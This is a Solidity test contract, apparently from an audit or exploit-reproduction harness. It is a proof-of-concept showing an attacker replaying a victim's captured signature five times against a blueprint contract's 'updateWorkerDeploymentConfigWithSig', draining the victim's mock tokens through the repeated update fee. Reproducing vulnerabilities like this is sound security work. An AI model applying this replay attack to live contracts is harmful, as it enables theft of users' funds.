// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L02_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker;
    bytes32 proj;
    bytes32 req;

    string constant SERVER = "app.crestal.network";
    string constant CONFIG = "updated-config";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        proj = keccak256("replay-project");
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            proj, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _signature() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        bytes memory sig = _signature();

        // Legitimate victim update, paying the update fee once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );

        // Attacker replays the captured signature repeatedly.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), proj, req, CONFIG, sig
            );
        }
        vm.stopPrank();

        assertEq(mockToken.balanceOf(victim), 400e18, "victim was not drained by replay");
    }
}
